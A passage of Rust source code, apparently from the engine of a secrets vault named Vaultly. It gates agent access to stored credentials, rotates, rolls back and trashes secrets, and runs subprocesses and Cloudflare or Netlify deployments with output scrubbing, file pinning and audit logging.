    /// returns only a boolean + message, never a credential value.
    pub async fn cf_accounts_health(
        &mut self,
        ctx: &CallerContext,
    ) -> Result<Vec<CfAccountHealth>> {
        let accounts = self.list_cf_accounts(ctx)?;
        let mut out = Vec::new();
        for a in accounts {
            if !a.cf_api {
                out.push(CfAccountHealth {
                    vault: a.vault,
                    ok: false,
                    message: "not permitted for this agent".to_string(),
                });
                continue;
            }
            match self.health_check(&a.vault, ctx).await {
                Ok((ok, msg)) => out.push(CfAccountHealth {
                    vault: a.vault,
                    ok,
                    message: msg,
                }),
                Err(e) => out.push(CfAccountHealth {
                    vault: a.vault,
                    ok: false,
                    message: e.to_string(),
                }),
            }
        }
        Ok(out)
    }

    /// Get a vault's human-readable label (agent-safe — non-secret).
    pub fn get_account_label(
        &mut self,
        vault_name: &str,
        ctx: &CallerContext,
    ) -> Result<Option<String>> {
        self.op(ctx, Operation::ReadKeys, vault_name)?;
        let key = self.require_unlocked_copy()?;
        self.store.get_vault_label(vault_name, &key)
    }

    /// Set or clear a vault's human-readable label (used as a Cloudflare
    /// account alias). `None` clears. Agent-safe — non-secret.
    pub fn set_account_label(
        &mut self,
        vault_name: &str,
        label: Option<&str>,
        ctx: &CallerContext,
    ) -> Result<()> {
        // The label is shown with the credential names, so it needs both.
        self.gate(ctx, Operation::ReadKeys, vault_name)?;
        self.op(ctx, Operation::Write, vault_name)?;
        // The label is authenticated by the vault file's AAD: re-sealed.
        let key = self.require_unlocked_copy()?;
        self.audited_mutation(
            "CF_ACCOUNT_LABEL",
            &format!("{}/{}", vault_name, label.unwrap_or("(cleared)")),
            ctx,
            |engine| {
                engine
                    .store
                    .set_vault_label(vault_name, label.map(|s| s.to_string()), &key)
            },
        )
    }

    pub fn list_keys(&mut self, vault_name: &str, ctx: &CallerContext) -> Result<Vec<String>> {
        self.op(ctx, Operation::ReadKeys, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let keys = self.store.list_keys(vault_name, &key)?;
        self.audit(
            "LIST_KEYS",
            &format!("{}: {} keys", vault_name, keys.len()),
            ctx,
        );
        Ok(keys)
    }

    /// WRITE-ONLY: store a secret. Cannot read back (for agents).
    pub fn add_secret(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        value: &str,
        ctx: &CallerContext,
    ) -> Result<()> {
        self.add_secret_with_expiry(vault_name, secret_key, value, None, ctx)
    }

    /// WRITE-ONLY: store a secret with an optional expiry (RFC 3339). Same
    /// agent-safety as `add_secret` — the value is never readable.
    pub fn add_secret_with_expiry(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        value: &str,
        expires_at: Option<&str>,
        ctx: &CallerContext,
    ) -> Result<()> {
        self.op_on_credential(ctx, Operation::Write, vault_name, secret_key, "vault_add")?;
        check_agent_key_name(ctx, secret_key)?;
        self.keep_traps_apart(ctx, vault_name, [secret_key])?;
        let key = self.require_unlocked_copy()?;
        self.audited_mutation(
            "ADD",
            &format!("{}/{} (value hidden)", vault_name, secret_key),
            ctx,
            |engine| {
                engine
                    .store
                    .set_secret_ex(vault_name, secret_key, value, expires_at, &key)
            },
        )
    }

    /// WRITE-ONLY: replace an existing secret with a new random value
    /// (rotation). Only Vaultly's copy changes, so a credential that its
    /// provider issues is refused. Never creates a vault or key, carries the
    /// previous lifetime forward unless told otherwise, keeps the old version
    /// in history and is audited as ROTATE. Returns the rotated secret's
    /// expiry.
    pub fn rotate_secret(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        value: &str,
        expiry: &crate::vault::RotationExpiry,
        ctx: &CallerContext,
    ) -> Result<Option<String>> {
        self.op_on_credential(
            ctx,
            Operation::Write,
            vault_name,
            secret_key,
            "vault_rotate",
        )?;
        if let Some(issuer) = credential_issuer(secret_key) {
            return Err(VaultError::InvalidRequest(format!(
                "'{secret_key}' comes from {issuer}, where a random value would not work. Create a new one at {issuer} and store it under the same name."
            )));
        }
        let key = self.require_unlocked_copy()?;
        self.audited_mutation(
            "ROTATE",
            &format!("{}/{} (value hidden)", vault_name, secret_key),
            ctx,
            |engine| {
                engine
                    .store
                    .rotate_secret(vault_name, secret_key, value, expiry, &key)
            },
        )
    }

    /// Agent-safe per-key metadata (timestamps + expiry) — NO values.
    pub fn list_keys_meta(
        &mut self,
        vault_name: &str,
        ctx: &CallerContext,
    ) -> Result<Vec<SecretMeta>> {
        self.op(ctx, Operation::ReadKeys, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let meta = self.store.get_secret_meta(vault_name, &key)?;
        let mut list: Vec<SecretMeta> = meta.into_values().collect();
        list.sort_by(|a, b| a.key.cmp(&b.key));
        self.audit(
            "LIST_KEYS_META",
            &format!("{}: {} keys", vault_name, list.len()),
            ctx,
        );
        Ok(list)
    }

    /// Meta for a single secret (timestamps + expiry, no value).
    pub fn secret_meta(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        ctx: &CallerContext,
    ) -> Result<SecretMeta> {
        self.op(ctx, Operation::ReadKeys, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let meta = self.store.get_secret_meta(vault_name, &key)?;
        let found = meta.get(secret_key).cloned().ok_or_else(|| {
            VaultError::SecretNotFound(secret_key.to_string(), vault_name.to_string())
        })?;
        self.audit("META", &format!("{}/{}", vault_name, secret_key), ctx);
        Ok(found)
    }

    /// Agent-safe: the names of secrets in `vault` that have expired (empty if
    /// none). Used to refuse `run` on expired secrets — never returns values.
    pub fn expired_keys(&mut self, vault_name: &str, ctx: &CallerContext) -> Result<Vec<String>> {
        let meta = self.list_keys_meta(vault_name, ctx)?;
        Ok(meta
            .into_iter()
            .filter(|m| m.expired)
            .map(|m| m.key)
            .collect())
    }

    /// Expired credentials in `vault`: those a new random value can replace,
    /// and those only their provider can renew.
    pub fn expired_by_remedy(
        &mut self,
        vault_name: &str,
        ctx: &CallerContext,
    ) -> Result<(Vec<String>, Vec<String>)> {
        let expired = self.expired_keys(vault_name, ctx)?;
        Ok(expired
            .into_iter()
            .partition(|key| credential_issuer(key).is_none()))
    }

    /// Agent-safe version history (timestamps + version index, no values).
    pub fn secret_history(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        ctx: &CallerContext,
    ) -> Result<Vec<SecretMeta>> {
        self.op(ctx, Operation::ReadKeys, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let history = self
            .store
            .get_secret_history(vault_name, secret_key, &key)?;
        self.audit(
            "HISTORY",
            &format!("{}/{}: {} versions", vault_name, secret_key, history.len()),
            ctx,
        );
        let now = chrono::Utc::now();
        Ok(history
            .iter()
            .enumerate()
            .map(|(i, e)| {
                // Reuse SecretMeta shape; key carries version index.
                SecretMeta {
                    key: format!("v{}", i),
                    created_at: e.created_at_shown(),
                    updated_at: e.updated_at.clone(),
                    expires_at: e.expires_at.clone(),
                    expired: e.is_expired(&now),
                    expiry_invalid: e.expiry_invalid(),
                    unknown_timestamps: e.created_at.is_empty(),
                }
            })
            .collect())
    }

    /// Restore a previous version (by 0-based index) as the current value.
    /// Returns true if restored. Audited; never returns the value.
    pub fn rollback_secret(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        version: usize,
        ctx: &CallerContext,
    ) -> Result<bool> {
        self.op_on_credential(
            ctx,
            Operation::Write,
            vault_name,
            secret_key,
            "vault_rollback",
        )?;
        let key = self.require_unlocked_copy()?;
        self.audited_change(
            "ROLLBACK",
            &format!("{}/{} version={}", vault_name, secret_key, version),
            ctx,
            |engine| {
                engine
                    .store
                    .restore_secret_version(vault_name, secret_key, version, &key)
            },
        )
    }

    /// List trashed secrets (metadata only, no values).
    pub fn list_trash(&mut self, vault_name: &str, ctx: &CallerContext) -> Result<Vec<TrashMeta>> {
        self.op(ctx, Operation::ReadKeys, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let items: Vec<TrashMeta> = self
            .store
            .list_trash(vault_name, &key)?
            .into_iter()
            .map(|t| TrashMeta {
                key: t.key,
                deleted_at: t.deleted_at,
                created_at: t.entry.created_at_shown(),
                expires_at: t.entry.expires_at.clone(),
            })
            .collect();
        self.audit(
            "LIST_TRASH",
            &format!("{}: {} items", vault_name, items.len()),
            ctx,
        );
        Ok(items)
    }

    /// Restore a trashed secret by key.
    pub fn restore_trash(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        ctx: &CallerContext,
    ) -> Result<bool> {
        self.op_on_credential(
            ctx,
            Operation::Write,
            vault_name,
            secret_key,
            "vault_trash_restore",
        )?;
        let key = self.require_unlocked_copy()?;
        self.audited_change(
            "RESTORE_TRASH",
            &format!("{}/{}", vault_name, secret_key),
            ctx,
            |engine| engine.store.restore_trash(vault_name, secret_key, &key),
        )
    }

    /// Purge all trashed secrets for a vault, including the purged values'
    /// history versions (so they cannot be rolled back into service).
    /// Permanent, so it needs `delete_vault` (not in the default agent
    /// operations), not `delete`.
    pub fn purge_trash(&mut self, vault_name: &str, ctx: &CallerContext) -> Result<bool> {
        self.op(ctx, Operation::DeleteVault, vault_name)?;
        let key = self.require_unlocked_copy()?;
        self.audited_change("PURGE_TRASH", vault_name, ctx, |engine| {
            engine.store.purge_trash(vault_name, &key)
        })
    }

    /// Permanently delete history for one secret (`Some`) or a whole vault
    /// (`None`). Requires the `delete` operation. Returns versions removed.
    pub fn purge_history(
        &mut self,
        vault_name: &str,
        secret_key: Option<&str>,
        ctx: &CallerContext,
    ) -> Result<usize> {
        self.op(ctx, Operation::Delete, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let detail = format!("{}/{}", vault_name, secret_key.unwrap_or("*"));
        let removed = self.audited_mutation("PURGE_HISTORY", &detail, ctx, |engine| {
            engine.store.purge_history(vault_name, secret_key, &key)
        })?;
        self.audit(
            "PURGE_HISTORY_RESULT",
            &format!("{detail} removed={removed}"),
            ctx,
        );
        Ok(removed)
    }

    pub fn delete_secret(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        ctx: &CallerContext,
    ) -> Result<bool> {
        self.op_on_credential(
            ctx,
            Operation::Delete,
            vault_name,
            secret_key,
            "vault_delete",
        )?;
        let key = self.require_unlocked_copy()?;
        self.audited_change(
            "DELETE",
            &format!("{}/{}", vault_name, secret_key),
            ctx,
            |engine| engine.store.delete_secret(vault_name, secret_key, &key),
        )
    }

    pub fn delete_vault(&mut self, vault_name: &str, ctx: &CallerContext) -> Result<bool> {
        let scope = OperationScope::delete_vault(vault_name);
        let guard = self.begin_operation(ctx, scope, Purpose::Perform)?;
        // Removal is recorded in the authenticated vault-set seal.
        let result = self
            .spend_approval(ctx)
            .and_then(|()| self.require_unlocked_copy())
            .and_then(|key| {
                self.audited_change("DELETE_VAULT", vault_name, ctx, |engine| {
                    engine.store.delete_vault(vault_name, &key)
                })
            });
        self.finish_operation(ctx, guard, result, |_| Outcome::succeeded(None))
    }

    /// Read a raw secret value. Human-only — agents are blocked by policy (read_value).
    pub fn get_secret_value(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        ctx: &CallerContext,
    ) -> Result<String> {
        self.op(ctx, Operation::ReadValue, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let value = self.store.get_secret(vault_name, secret_key, &key)?;
        match value {
            Some(v) => {
                self.audit("GET", &format!("{}/{}", vault_name, secret_key), ctx);
                Ok(v)
            }
            None => Err(VaultError::SecretNotFound(
                secret_key.to_string(),
                vault_name.to_string(),
            )),
        }
    }

    pub fn import_secrets(
        &mut self,
        vault_name: &str,
        entries: &Map<String, Value>,
        ctx: &CallerContext,
    ) -> Result<usize> {
        self.op(ctx, Operation::Write, vault_name)?;
        for name in entries.keys() {
            check_agent_key_name(ctx, name)?;
        }
        self.keep_traps_apart(ctx, vault_name, entries.keys().map(String::as_str))?;
        let key = self.require_unlocked_copy()?;
        self.audited_mutation(
            "IMPORT",
            &format!("{}: {} secrets", vault_name, entries.len()),
            ctx,
            |engine| engine.store.import_secrets(vault_name, entries, &key),
        )
    }

    /// Read all secret values (human-only — agents are blocked by read_value policy).
    pub fn get_secrets(
        &mut self,
        vault_name: &str,
        ctx: &CallerContext,
    ) -> Result<Map<String, Value>> {
        self.op(ctx, Operation::ReadValue, vault_name)?;
        let secrets = self.read_secrets(vault_name)?;
        // The bulk plaintext read (`vaultly env`, plaintext export) is the
        // most sensitive read path: record it (names and count, never values).
        self.audit(
            "READ_ALL",
            &format!("{}: {} keys", vault_name, secrets.len()),
            ctx,
        );
        Ok(secrets)
    }

    /// Internal: read secrets for injection/CF calls.
    /// No read_value check — callers (run, cf_api, ...) already gate on their
    /// own policy operation, and agents are allowed to use values downstream.
    fn read_secrets(&mut self, vault_name: &str) -> Result<Map<String, Value>> {
        let key = self.require_unlocked_copy()?;
        self.store.get_secrets(vault_name, &key)
    }

    /// Expiry is checked for direct brokerage too, not only for generic
    /// subprocess injection. Any expired credential in `keys` that is actually
    /// present in the vault fails the operation before a request is made.
    fn reject_expired_keys(
        &mut self,
        vault_name: &str,
        secrets: &Map<String, Value>,
        keys: &[&str],
    ) -> Result<()> {
        let key = self.require_unlocked_copy()?;
        let meta = self.store.get_secret_meta(vault_name, &key)?;
        match meta.iter().find(|(name, m)| {
            m.expired && keys.contains(&name.as_str()) && secrets.contains_key(name.as_str())
        }) {
            Some((name, m)) => Err(Self::expired_error(vault_name, name, m)),
            None => Ok(()),
        }
    }

    /// The caller is authorized for the vault by now, so naming the key is
    /// no more than `vault_keys` shows it.
    fn expired_error(vault: &str, name: &str, meta: &SecretMeta) -> VaultError {
        VaultError::CredentialExpired(format!(
            "'{name}' in vault '{vault}' expired{}. Replace it with a new one from the provider; updating only the date does not renew it there",
            meta.expires_at
                .as_deref()
                .map(|at| format!(" on {at}"))
                .unwrap_or_default()
        ))
    }

    // ─── Command Execution (with scrubbing) ───────────────

    pub async fn run(
        &mut self,
        vault_name: &str,
        command: &str,
        args: &[String],
        opts: &RunOptions<'_>,
        ctx: &CallerContext,
    ) -> Result<RunResult> {
        self.op(ctx, Operation::Run, vault_name)?;

        self.run_with_secrets(vault_name, command, args, opts, ctx, "RUN")
            .await
    }

    /// Run a command with an explicit secret allowlist after the caller has
    /// already authorized a higher-level operation such as deployment. This
    /// deliberately does not grant the generic `run` operation: validated
    /// deployment targets need a scoped subprocess without turning the agent
    /// interface into arbitrary command execution.
    async fn run_with_secrets(
        &mut self,
        vault_name: &str,
        command: &str,
        args: &[String],
        opts: &RunOptions<'_>,
        ctx: &CallerContext,
        audit_action: &str,
    ) -> Result<RunResult> {
        let vault_exists = self.store.vault_exists(vault_name)?;
        let secrets = self.read_secrets(vault_name)?;
        self.reject_expired_keys(vault_name, &secrets, CF_CREDENTIAL_KEYS)?;
        // `allowed_keys` restricts which secrets are injected into the child
        // (env allowlist). None = inject every key that is a plain shell
        // identifier and not a code-executing variable (NODE_OPTIONS, BASH_ENV,
        // LD_PRELOAD, ...); such keys are injected only when named explicitly.
        let allowed = |key: &str| match opts.allowed_keys {
            Some(keys) => {
                keys.iter().any(|k| k == key) && crate::env_names::injectable_when_named(key)
            }
            None => crate::env_names::injectable_by_default(key),
        };
        let key = self.require_unlocked_copy()?;
        if let Some((name, meta)) = self
            .store
            .get_secret_meta(vault_name, &key)?
            .iter()
            .find(|(name, meta)| allowed(name) && meta.expired)
        {
            return Err(Self::expired_error(vault_name, name, meta));
        }
        let secret_keys: Vec<String> = secrets.keys().filter(|k| allowed(k)).cloned().collect();
        // Redact every value of every vault (not only the injected keys: a
        // child can print any credential that also lives in a repository
        // file), plus the resolved values actually injected below.
        // An incomplete set is an error here, before anything runs.
        let mut redaction = self.redaction_values()?;
        redaction.extend(
            secrets
                .iter()
                .filter(|(k, _)| allowed(k))
                .filter_map(|(_, v)| v.as_str())
                .map(str::to_owned),
        );

        if secret_keys.is_empty() {
            return Err(if vault_exists {
                VaultError::VaultEmpty(vault_name.to_string())
            } else {
                VaultError::VaultNotFound(vault_name.to_string())
            });
        }

        // Audit metadata must never become a plaintext backup of a credential
        // supplied on the command line: record the program, the argument
        // count and the injected key names only, never the argv. The entry
        // is mandatory: no credential-bearing subprocess starts unaudited.
        let secret_values: Vec<&str> = redaction.iter().map(String::as_str).collect();
        let scrubbed_command = scrub_output(command, &secret_values);
        self.audit_required(
            audit_action,
            &format!(
                "vault={} program=\"{}\" args={} secrets=[{}]",
                vault_name,
                scrubbed_command,
                args.len(),
                secret_keys.join(",")
            ),
            ctx,
        )?;

        // Resolve in-vault secret references (${KEY}) so one secret can compose
        // another, mirroring Doppler/Phase reference syntax. Resolution is
        // single-pass, stays inside the same vault, and - critically - only
        // uses APPROVED keys. A disallowed key must never be injected into the
        // child or escape output scrubbing; unknown refs are left verbatim.
        let resolve = |raw: &str| -> String {
            let mut out = raw.to_string();
            for (rk, rv) in &secrets {
                if !allowed(rk) {
                    continue;
                }
                if let Some(rv) = rv.as_str() {
                    out = out.replace(&format!("${{{}}}", rk), rv);
                }
            }
            out
        };
        let env: Vec<(String, String)> = secrets
            .iter()
            .filter(|(k, _)| allowed(k))
            .filter_map(|(k, v)| v.as_str().map(|s| (k.clone(), resolve(s))))
            .collect();
        // Composite values (`svc:${API_PASS}`) are injected resolved; redact
        // the resolved form too, not only the raw stored values.
        let mut secret_values = secret_values;
        let resolved: Vec<&str> = env.iter().map(|(_, v)| v.as_str()).collect();
        secret_values.extend(resolved);

        self.enforce_executable_pins(command, ctx)?;
        self.note_provider_change();
        let result = self
            .spawn(
                command,
                args,
                &env,
                opts.cwd,
                opts.timeout_ms.unwrap_or(DEFAULT_TIMEOUT_MS),
                None,
            )
            .await?;

        // SCRUB secret values from output before returning
        let scrubbed_stdout = scrub_output(&result.stdout, &secret_values);
        let scrubbed_stderr = scrub_output(&result.stderr, &secret_values);
        let was_scrubbed = scrubbed_stdout != result.stdout || scrubbed_stderr != result.stderr;

        if was_scrubbed {
            self.audit(
                "SCRUB",
                &format!(
                    "Scrubbed secret values from output of: {}",
                    scrubbed_command
                ),
                ctx,
            );
        }

        Ok(RunResult {
            stdout: scrubbed_stdout,
            stderr: scrubbed_stderr,
            code: result.code,
            secrets_injected: secret_keys,
            scrubbed: was_scrubbed,
        })
    }

    /// Run a raw command string (parses into command + args)
    pub async fn run_command(
        &mut self,
        vault_name: &str,
        command_str: &str,
        opts: &RunOptions<'_>,
        ctx: &CallerContext,
    ) -> Result<RunResult> {
        let parts =
            shell_words::split(command_str).unwrap_or_else(|_| vec![command_str.to_string()]);
        let (cmd, args) = match parts.split_first() {
            Some((c, rest)) => (c.clone(), rest.to_vec()),
            None => {
                return Err(VaultError::CommandSpawn(
                    String::new(),
                    "Empty command".into(),
                ))
            }
        };
        self.run(vault_name, &cmd, &args, opts, ctx).await
    }

    /// Run a fixed build command without anything from a vault or from
    /// Vaultly's own environment. Deployment targets use this so project build
    /// scripts never receive a provider's credentials.
    ///
    /// `env` holds variables that the project's own config declares.
    async fn run_without_secrets(
        &mut self,
        target_id: &str,
        command_str: &str,
        env: &[(String, String)],
        opts: &RunOptions<'_>,
        ctx: &CallerContext,
    ) -> Result<RunResult> {
        let parts = shell_words::split(command_str)?;
        let (cmd, args) = parts
            .split_first()
            .ok_or_else(|| VaultError::CommandSpawn(String::new(), "Empty build command".into()))?;
        // The registered target identifies the command (`deploy_targets`
        // shows it); the audit line never repeats the command line itself.
        // The program comes from the owner-registered build command, so it
        // is still scrubbed.
        let program = self.scrub_audit_field(
            &Path::new(cmd)
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_default(),
        );
        // The build gets no credentials, but repository files (a committed
        // `.env`, a config) can hold the same values as a vault. Failure and
        // timeout tails reach the agent, so redact every value the store
        // knows, old ones included (3.11). Read before the build, which may
        // outlive the session; an incomplete set stops it here.
        let values = self.redaction_values()?;
        self.audit_required(
            "BUILD",
            &format!(
                "target={} program=\"{}\" args={}",
                target_id,
                program,
                args.len()
            ),
            ctx,
        )?;
        let mut result = self
            .spawn(
                cmd,
                args,
                env,
                opts.cwd,
                opts.timeout_ms.unwrap_or(DEFAULT_TIMEOUT_MS),
                None,
            )
            .await?;
        let refs: Vec<&str> = values.iter().map(String::as_str).collect();
        let stdout = scrub_output(&result.stdout, &refs);
        let stderr = scrub_output(&result.stderr, &refs);
        result.scrubbed = stdout != result.stdout || stderr != result.stderr;
        result.stdout = stdout;
        result.stderr = stderr;
        Ok(result)
    }

    /// Resolve programs from `dirs` only, so the sandbox's stand-ins win over
    /// installed tools.
    pub(crate) fn trust_only(&mut self, dirs: Vec<PathBuf>) {
        self.trusted_system_dirs = Vec::new();
        self.trusted_extra_dirs = dirs;
    }

    /// Deploy a registered target. The caller supplies only the target
    /// metadata selected by a human; account/project values are never accepted
    /// as per-request agent arguments.
    pub async fn deploy_target(
        &mut self,
        target: &DeploymentTarget,
        ctx: &CallerContext,
    ) -> Result<DeploymentResult> {
        self.deploy_target_with(target, DeployOptions::default(), ctx)
            .await
    }

    /// [`deploy_target`](Self::deploy_target) with owner options. Every
    /// option is owner-only: an agent caller that sets one is refused before
    /// anything runs.
    pub async fn deploy_target_with(
        &mut self,
        target: &DeploymentTarget,
        options: DeployOptions,
        ctx: &CallerContext,
    ) -> Result<DeploymentResult> {
        if Self::is_agent(ctx) && options.allow_secret_in_output {
            return Err(VaultError::Policy(
                "Only the owner (human mode) can publish a build the secret scan flagged".into(),
            ));
        }
        target.validate().map_err(VaultError::Policy)?;
        Self::verify_target_config_digest(target)?;
        let guard = self.begin_operation(ctx, OperationScope::deploy(target), Purpose::Perform)?;
        let result = self.deploy_authorized(target, options, ctx).await;
        self.finish_operation(ctx, guard, result, Self::deploy_outcome)
    }

    fn deploy_outcome(deployed: &DeploymentResult) -> Outcome {
        Outcome {
            state: match deployed.verification {
                Some(Verification::Confirmed) => OperationState::Succeeded,
                Some(Verification::Pending) => OperationState::Submitted,
                _ => OperationState::Unverified,
            },
            verification: deployed.verification,
            unverified: deployed.unverified.clone(),
            provider_reference: deployed.deployment_id.clone(),
            url: deployed.url.clone(),
            error_code: None,
        }
    }

    async fn deploy_authorized(
        &mut self,
        target: &DeploymentTarget,
        options: DeployOptions,
        ctx: &CallerContext,
    ) -> Result<DeploymentResult> {
        let netlify = target.provider == DeploymentProvider::Netlify;
        if !netlify {
            // Before the build: the pipeline reads the account as well.
            self.gate(ctx, Operation::CfApi, &target.vault)?;
        }
        self.validate_agent_target(target, ctx)?;
        if target.worker_package_deploy || netlify {
            // Fail before the build; checked again right before the spawn.
            Self::verify_agent_package_pins(target, ctx)?;
        }

        let build_env = if netlify {
            self.netlify_build_environment(target)?
        } else {
            let account_id = self.cf_account_id(&target.vault)?;
            if account_id != target.account_id {
                return Err(VaultError::Policy(format!(
                    "Deployment target '{}' is bound to a different Cloudflare account",
                    target.id
                )));
            }
            Vec::new()
        };

        // Spawn in the canonical directory, never the raw stored path.
        let project_dir = fs::canonicalize(&target.project_dir)?;
        let project_dir_str = project_dir.to_string_lossy().to_string();
        let build = self
            .run_without_secrets(
                &target.id,
                &target.build_command,
                &build_env,
                &RunOptions {
                    cwd: Some(&project_dir_str),
                    timeout_ms: Some(1_800_000),
                    allowed_keys: None,
                },
                ctx,
            )
            .await?;
        if build.code != 0 {
            return Err(VaultError::CommandFailed(
                format!("Build for target '{}'", target.id),
                build.code,
                failure_output_detail(&build.stdout, &build.stderr),
            ));
        }

        // A build may outlive the unlock, the grant or the approval, or
        // change local target metadata.
        self.op(ctx, Operation::Deploy, &target.vault)?;
        self.validate_agent_target(target, ctx)?;
        if !netlify && self.cf_account_id(&target.vault)? != target.account_id {
            return Err(VaultError::Policy(
                "Deployment account changed during build".into(),
            ));
        }
        Self::verify_target_config_digest(target)?;

        match target.provider {
            DeploymentProvider::Pages => {
                let output_dir = resolve_output_dir(&project_dir, &target.output_dir)?;
                self.deploy_pages_files(target, &output_dir, options, ctx)
                    .await
            }
            DeploymentProvider::Netlify => {
                Self::verify_agent_package_pins(target, ctx)?;
                let output_dir = resolve_output_dir(&project_dir, &target.output_dir)?;
                self.deploy_netlify_files(target, &output_dir, options, ctx)
                    .await
            }
            DeploymentProvider::Worker => {
                self.spend_approval(ctx)?;
                // Declared D1/R2 storage exists before the first publish.
                let mut target = target.clone();
                if let Some(digest) = self.bootstrap_target_storage(&target, ctx).await? {
                    // It wrote the new database id into the pinned config.
                    target.config_digest = Some(digest);
                }
                self.deploy_worker(&target, &project_dir, ctx).await
            }
        }
    }

    /// Agent callers get a credentialed `npm run` only while the repository
    /// files pinned at adoption (package.json with every script body, .npmrc,
    /// lockfile) are unchanged. Humans are trusted with their own repository.
    /// A Netlify site is held to the same, although its build gets nothing.
    fn verify_agent_package_pins(target: &DeploymentTarget, ctx: &CallerContext) -> Result<()> {
        if !Self::is_agent(ctx) {
            return Ok(());
        }
        let readopt = format!(
            "An owner must review the repository and re-adopt the target in human mode \
(VAULTLY_HUMAN_MODE=1 vaultly target adopt --vault {} --config <{}>) to pin it; \
agents cannot re-pin.",
            target.vault,
            target.provider.config_name()
        );
        let refused = if target.provider == DeploymentProvider::Netlify {
            "so an agent cannot build and publish it"
        } else {
            "so its npm scripts cannot run with credentials for an agent"
        };
        let package = fs::canonicalize(&target.project_dir)?.join("package.json");
        let package = package.to_string_lossy();
        if !target.pinned_files.iter().any(|pin| pin.path == package) {
            return Err(VaultError::Policy(format!(
                "Deployment target '{}' has no pinned package.json, {refused}. {readopt}",
                target.id
            )));
        }
        let drifted = pinned_file_drift(&target.pinned_files).map_err(VaultError::Policy)?;
        if !drifted.is_empty() {
            return Err(VaultError::Policy(format!(
                "Deployment target '{}': {} changed since adoption, {refused}. {readopt}",
                target.id,
                drifted.join(", ")
            )));
        }
        Ok(())
    }

    fn validate_agent_target(&self, target: &DeploymentTarget, ctx: &CallerContext) -> Result<()> {
        if Self::is_agent(ctx) {
            self.check_registered(target)?;
            if target.provider == DeploymentProvider::Worker && !target.worker_package_deploy {
                return Err(VaultError::Policy(
                    "Agent deployments require a dynamically adopted Worker target".into(),
                ));
            }
            let (workspace, target_dir) = self.workspace_of(target)?;
            if target.worker_package_deploy {
                let configs: Vec<_> = DEFAULT_WRANGLER_CONFIGS
                    .iter()
                    .map(|name| target_dir.join(name))
                    .filter(|path| path.is_file())
                    .collect();
                if configs.len() != 1 {
                    return Err(VaultError::Policy(
                        "Worker target requires exactly one default Wrangler config".into(),
                    ));
                }
                // The digest-pinned file must be the config Wrangler reads.
                if let Some(pinned) = &target.config_path {
                    if fs::canonicalize(&configs[0]).ok() != Some(PathBuf::from(pinned)) {
                        return Err(VaultError::Policy(
                            "The adopted Wrangler config is not the project's default config; re-adopt the target from its default config".into(),
                        ));
                    }
                }
                let spec = discover_deployment_spec(&configs[0], &workspace)
                    .map_err(VaultError::Policy)?;
                if spec.provider != target.provider
                    || spec.project != target.project
                    || spec.project_dir != target_dir
                    || spec.build_command != target.build_command
                    || spec.worker_package_deploy != target.worker_package_deploy
                {
                    return Err(VaultError::Policy(
                        "Worker config no longer matches adopted target".into(),
                    ));
                }
            }
        }
        Ok(())
    }

    fn check_registered(&self, target: &DeploymentTarget) -> Result<()> {
        let targets = self.store.load_deployment_targets()?;
        if targets.contains(target) {
            return Ok(());
        }
        Err(VaultError::Policy(
            "Deployment target is not registered with this exact metadata".into(),
        ))
    }

    /// The current workspace and the target's directory, which must be in it.
    fn workspace_of(&self, target: &DeploymentTarget) -> Result<(PathBuf, PathBuf)> {
        let workspace = self.workspace()?;
        let target_dir = fs::canonicalize(&target.project_dir).map_err(|e| {
            VaultError::Policy(format!(
                "cannot resolve deployment target directory '{}': {e}",
                target.project_dir
            ))
        })?;
        if !target_dir.starts_with(&workspace) {
            return Err(VaultError::Policy(format!(
                "Agent deployment target directory must be inside the current workspace: {}. \
Run this command from the repository that owns '{}' (its root or a subdirectory).",
                target_dir.display(),
                target.project_dir
            )));
        }
        Ok((workspace, target_dir))
    }

    /// Exactly one Cloudflare authentication method for a subprocess: the
    /// scoped token when present, otherwise the email + global key pair, plus
    /// `CLOUDFLARE_ACCOUNT_ID`. Never both methods. The global-key fallback
    /// is audited because that key reaches every account of its user.
    fn cf_subprocess_auth_keys(
        &mut self,
        target: &DeploymentTarget,
        ctx: &CallerContext,
    ) -> Result<Vec<String>> {
        let auth_secrets = self.read_secrets(&target.vault)?;
        self.reject_forbidden_global_key(&target.vault, &auth_secrets, ctx)?;
        if auth_secrets
            .get("CLOUDFLARE_API_TOKEN")
            .and_then(Value::as_str)
            .is_some()
        {
            return Ok(vec![
                "CLOUDFLARE_API_TOKEN".to_string(),
                "CLOUDFLARE_ACCOUNT_ID".to_string(),
            ]);
        }
        self.audit(
            "CF_GLOBAL_KEY",
            &format!(
                "target={} vault={} subprocess receives the user-level global API key (no CLOUDFLARE_API_TOKEN in vault)",
                target.id, target.vault
            ),
            ctx,
        );
        Ok(vec![
            "CLOUDFLARE_EMAIL".to_string(),
            "CLOUDFLARE_API_KEY".to_string(),
            "CLOUDFLARE_ACCOUNT_ID".to_string(),
        ])
    }

    /// Dynamically adopted Workers run the repository's fixed package deploy
    /// script. This preserves package predeploy guards (remote migrations and
    /// required secret checks) while Vaultly injects only the approved
    /// Cloudflare credentials. Legacy human targets retain the old fixed
    /// Wrangler path. `project_dir` is canonical.
    async fn deploy_worker(
        &mut self,
        target: &DeploymentTarget,
        project_dir: &Path,
        ctx: &CallerContext,
    ) -> Result<DeploymentResult> {
        let allowed_keys = self.cf_subprocess_auth_keys(target, ctx)?;
        let cwd = project_dir.to_string_lossy().to_string();
        let started = chrono::Utc::now();
        let (command, args) = if target.worker_package_deploy {
            Self::verify_agent_package_pins(target, ctx)?;
            self.audit(
                "DEPLOY_SCRIPTS",
                &format!(
                    "target={} npm=[{}]",
                    target.id,
                    resolved_npm_scripts(project_dir, "deploy")
                        .unwrap_or_default()
                        .join(",")
                ),
                ctx,
            );
            ("npm", npm_run_args("deploy"))
        } else {
